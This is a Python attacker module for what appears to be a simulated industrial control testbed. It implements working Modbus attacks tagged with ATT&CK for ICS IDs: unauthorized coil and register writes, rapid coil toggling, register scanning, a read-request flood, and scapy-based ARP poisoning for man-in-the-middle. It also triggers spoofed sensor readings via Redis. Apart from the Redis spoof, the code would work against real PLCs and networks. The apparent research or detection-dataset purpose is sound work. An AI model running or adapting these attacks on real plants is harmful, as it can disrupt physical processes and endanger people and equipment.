import json
import os
import time
import logging
import uuid

from pymodbus import client as pymodbus_client

from src.common.sim_sync import SimSync
from src.common.plant_config import MODBUS_SERVER_CONFIG

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
)
log = logging.getLogger("attacker")

ModbusTcpClient = getattr(pymodbus_client, "ModbusTcpClient")


# ---------------------------------------------------------------------------
# Attack implementations
# ---------------------------------------------------------------------------

def _run_write_attack(client, sync, attack_type, register_addr, attack_value,
                      end_tick, interval_sec):
    """FC05 or FC06 repeated write (modify_parameter / unauthorized_cmd / manipulate_io)."""
    while sync.current_tick() < end_tick:
        try:
            if not client.connected:
                client.connect()
            if attack_type == "unauthorized_cmd":
                client.write_coil(address=register_addr, value=bool(attack_value), slave=1)
            else:
                client.write_register(address=register_addr, value=attack_value, slave=1)
        except Exception:
            log.exception("Write failed")
        time.sleep(interval_sec)


def _run_brute_force_io(client, sync, register_addr, end_tick, interval_sec):
    """T0806: Rapidly toggle a coil ON/OFF."""
    toggle = True
    count = 0
    while sync.current_tick() < end_tick:
        try:
            if not client.connected:
                client.connect()
            client.write_coil(address=register_addr, value=toggle, slave=1)
            count += 1
            toggle = not toggle
        except Exception:
            log.exception("FC05 brute force write failed")
        time.sleep(interval_sec)
    log.info("Brute force I/O: sent %d toggles", count)


def _run_register_scan(client, sync, end_tick):
    """T0861: Sequential scan of all HR and Coil addresses."""
    hr_size = MODBUS_SERVER_CONFIG["hr_block_size"]
    coil_size = MODBUS_SERVER_CONFIG["coil_block_size"]

    log.info("Scanning HR 0..%d", hr_size - 1)
    found_hr = []
    for addr in range(hr_size):
        if sync.current_tick() >= end_tick:
            break
        try:
            if not client.connected:
                client.connect()
            resp = client.read_holding_registers(address=addr, count=1, slave=1)
            if not resp.isError():
                val = resp.registers[0]
                if val != 0:
                    found_hr.append((addr, val))
        except Exception:
            pass
        time.sleep(0.05)

    log.info("Scanning Coils 0..%d", coil_size - 1)
    found_coil = []
    for addr in range(coil_size):
        if sync.current_tick() >= end_tick:
            break
        try:
            if not client.connected:
                client.connect()
            resp = client.read_coils(address=addr, count=1, slave=1)
            if not resp.isError():
                val = resp.bits[0]
                if val:
                    found_coil.append((addr, val))
        except Exception:
            pass
        time.sleep(0.05)

    log.info("Scan complete. Non-zero HRs: %s", found_hr)
    log.info("Scan complete. Active Coils: %s", found_coil)


def _run_arp_mitm(sync, target_a_ip, target_b_ip, end_tick, interval_sec):
    """T0830: ARP spoofing — poison ARP caches so both targets see attacker's MAC for the other's IP."""
    from scapy.all import Ether, ARP, get_if_list, get_if_hwaddr, sendp, srp, conf
    import subprocess

    conf.verb = 0

    # Find the OT network interface (the one with an IP in 172.20.0.x range)
    iface = None
    my_mac = None
    try:
        result = subprocess.run(["ip", "-o", "-4", "addr", "show"], capture_output=True, text=True)
        for line in result.stdout.strip().split("\n"):
            parts = line.split()
            if len(parts) >= 4 and "172.20.0." in parts[3]:
                iface = parts[1]
                break
    except Exception:
        pass

    if iface is None:
        iface = conf.iface
    my_mac = get_if_hwaddr(iface)
    log.info("ARP MitM: iface=%s my_mac=%s", iface, my_mac)
    log.info("ARP MitM: poisoning %s <-> %s", target_a_ip, target_b_ip)

    # Resolve real MAC addresses of targets
    def get_mac(ip):
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), timeout=3, iface=iface)
        for _, rcv in ans:
            return rcv[Ether].src
        return None

    mac_a = get_mac(target_a_ip)
    mac_b = get_mac(target_b_ip)
    log.info("ARP MitM: resolved %s=%s, %s=%s", target_a_ip, mac_a, target_b_ip, mac_b)

    if not mac_a or not mac_b:
        log.error("ARP MitM: failed to resolve MAC addresses")
        return

    # Enable IP forwarding so traffic still flows
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("1")
    except Exception:
        log.warning("ARP MitM: could not enable IP forwarding")

    # Poison ARP caches
    # Tell target_a: target_b_ip is at my_mac
    # Tell target_b: target_a_ip is at my_mac
    pkt_a = Ether(dst=mac_a) / ARP(op="is-at", psrc=target_b_ip, hwsrc=my_mac, pdst=target_a_ip, hwdst=mac_a)
    pkt_b = Ether(dst=mac_b) / ARP(op="is-at", psrc=target_a_ip, hwsrc=my_mac, pdst=target_b_ip, hwdst=mac_b)

    count = 0
    while sync.current_tick() < end_tick:
        sendp(pkt_a, iface=iface, verbose=False)
        sendp(pkt_b, iface=iface, verbose=False)
        count += 1
        time.sleep(interval_sec)

    # Restore ARP tables
    restore_a = Ether(dst=mac_a) / ARP(op="is-at", psrc=target_b_ip, hwsrc=mac_b, pdst=target_a_ip, hwdst=mac_a)
    restore_b = Ether(dst=mac_b) / ARP(op="is-at", psrc=target_a_ip, hwsrc=mac_a, pdst=target_b_ip, hwdst=mac_b)
    for _ in range(5):
        sendp(restore_a, iface=iface, verbose=False)
        sendp(restore_b, iface=iface, verbose=False)
        time.sleep(0.2)

    log.info("ARP MitM: sent %d poison pairs, ARP restored", count)


def _run_dos_flood(client, sync, register_addr, end_tick):
    """T0814: Flood PLC with FC03 requests at maximum rate."""
    count = 0
    errors = 0
    while sync.current_tick() < end_tick:
        try:
            if not client.connected:
                client.connect()
            client.read_holding_registers(address=register_addr, count=1, slave=1)
            count += 1
        except Exception:
            errors += 1
            try:
                client.close()
            except Exception:
                pass
    log.info("DoS flood: sent %d requests, %d errors", count, errors)


def _run_spoof_reporting(sync, scenario, duration_ticks):
    """T0856: Trigger physics-level sensor bias via Redis attack:control."""
    start_tick = sync.current_tick()
    cmd_id = uuid.uuid4().hex[:8]
    sync.r.hset("attack:control", mapping={
        "cmd_id": cmd_id,
        "action": "trigger",
        "scenario": scenario,
        "start_tick": str(start_tick),
        "duration_ticks": str(duration_ticks),
    })
    log.info("Triggered spoof_reporting via Redis: scenario=%s start=%d duration=%d",
             scenario, start_tick, duration_ticks)

    end_tick = start_tick + duration_ticks
    while sync.current_tick() < end_tick:
        time.sleep(1.0)

    # Clear the attack
    cmd_id = uuid.uuid4().hex[:8]
    sync.r.hset("attack:control", mapping={
        "cmd_id": cmd_id,
        "action": "stop",
    })
    log.info("Spoof reporting stopped")


# ---------------------------------------------------------------------------
# Dispatch
# ---------------------------------------------------------------------------

def _dispatch_attack(phase, sync):
    """Execute a single attack phase from a schedule entry."""
    attack_type = phase["type"]
    start_tick = phase["start_tick"]
    duration_ticks = phase["duration_ticks"]
    note = phase.get("note", "")

    log.info("Waiting for tick %d … (%s)", start_tick, note)
    while sync.current_tick() < start_tick:
        time.sleep(0.5)

    log.info("Phase started at tick %d: %s", sync.current_tick(), note)

    if attack_type == "spoof_reporting":
        _run_spoof_reporting(sync, phase["scenario"], duration_ticks)
        return

    if attack_type == "arp_mitm":
        target_a = phase["host"]
        target_b = phase.get("target_b", "172.20.0.100")
        interval_sec = phase.get("interval_sec", 2.0)
        end_tick = start_tick + duration_ticks
        _run_arp_mitm(sync, target_a, target_b, end_tick, interval_sec)
        log.info("Phase finished at tick %d: %s", sync.current_tick(), note)
        return

    host = phase["host"]
    port = phase["port"]
    register_addr = phase["addr"]
    attack_value = phase["value"]
    interval_sec = phase.get("interval_sec", 1.0)
    end_tick = start_tick + duration_ticks

    client = ModbusTcpClient(host, port=port, timeout=3)
    client.connect()

    if attack_type == "brute_force_io":
        _run_brute_force_io(client, sync, register_addr, end_tick, interval_sec)
    elif attack_type == "register_scan":
        _run_register_scan(client, sync, end_tick)
    elif attack_type == "dos_flood":
        _run_dos_flood(client, sync, register_addr, end_tick)
    else:
        _run_write_attack(client, sync, attack_type, register_addr, attack_value,
                          end_tick, interval_sec)

    # Restore original value if specified
    restore = phase.get("restore")
    if restore is not None and attack_type not in ("register_scan", "dos_flood", "brute_force_io"):
        log.info("Restoring register %d to %d", register_addr, restore)
        try:
            if not client.connected:
                client.connect()
            if attack_type == "unauthorized_cmd":
                client.write_coil(address=register_addr, value=bool(restore), slave=1)
            else:
                client.write_register(address=register_addr, value=int(restore), slave=1)
        except Exception:
            log.exception("Restore write failed")

    client.close()
    log.info("Phase finished at tick %d: %s", sync.current_tick(), note)


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    schedule_file = os.getenv("ATTACK_SCHEDULE_FILE", "")
    sync = SimSync()

    log.info("Waiting for simulation to start …")
    sync.await_running()

    if schedule_file:
        # Schedule mode: execute multiple attack phases
        with open(schedule_file, encoding="utf-8") as f:
            schedule = json.load(f)
        log.info("Loaded schedule with %d phases from %s", len(schedule), schedule_file)
        for i, phase in enumerate(schedule):
            log.info("=== Phase %d/%d ===", i + 1, len(schedule))
            _dispatch_attack(phase, sync)
        log.info("=== All %d phases completed ===", len(schedule))
    else:
        # Single attack mode (backward compatible)
        attack_type = os.getenv("ATTACK_TYPE", "modify_parameter")
        target_host = os.getenv("TARGET_HOST", "172.20.0.20")
        target_port = int(os.getenv("TARGET_PORT", "502"))
        register_addr = int(os.getenv("REGISTER_ADDR", "110"))
        attack_value = int(os.getenv("ATTACK_VALUE", "1400"))
        attack_start_tick = int(os.getenv("ATTACK_START_TICK", "3000"))
        attack_duration_ticks = int(os.getenv("ATTACK_DURATION_TICKS", "1200"))
        attack_interval_sec = float(os.getenv("ATTACK_INTERVAL_SEC", "1.0"))
        restore_value_raw = os.getenv("RESTORE_VALUE", "")

        phase = {
            "type": attack_type,
            "host": target_host,
            "port": target_port,
            "addr": register_addr,
            "value": attack_value,
            "start_tick": attack_start_tick,
            "duration_ticks": attack_duration_ticks,
            "interval_sec": attack_interval_sec,
            "note": f"single: {attack_type}",
        }
        if restore_value_raw:
            phase["restore"] = int(restore_value_raw)
        target_b = os.getenv("TARGET_B", "")
        if target_b:
            phase["target_b"] = target_b

        _dispatch_attack(phase, sync)

    log.info("Attacker exiting.")


if __name__ == "__main__":
    main()
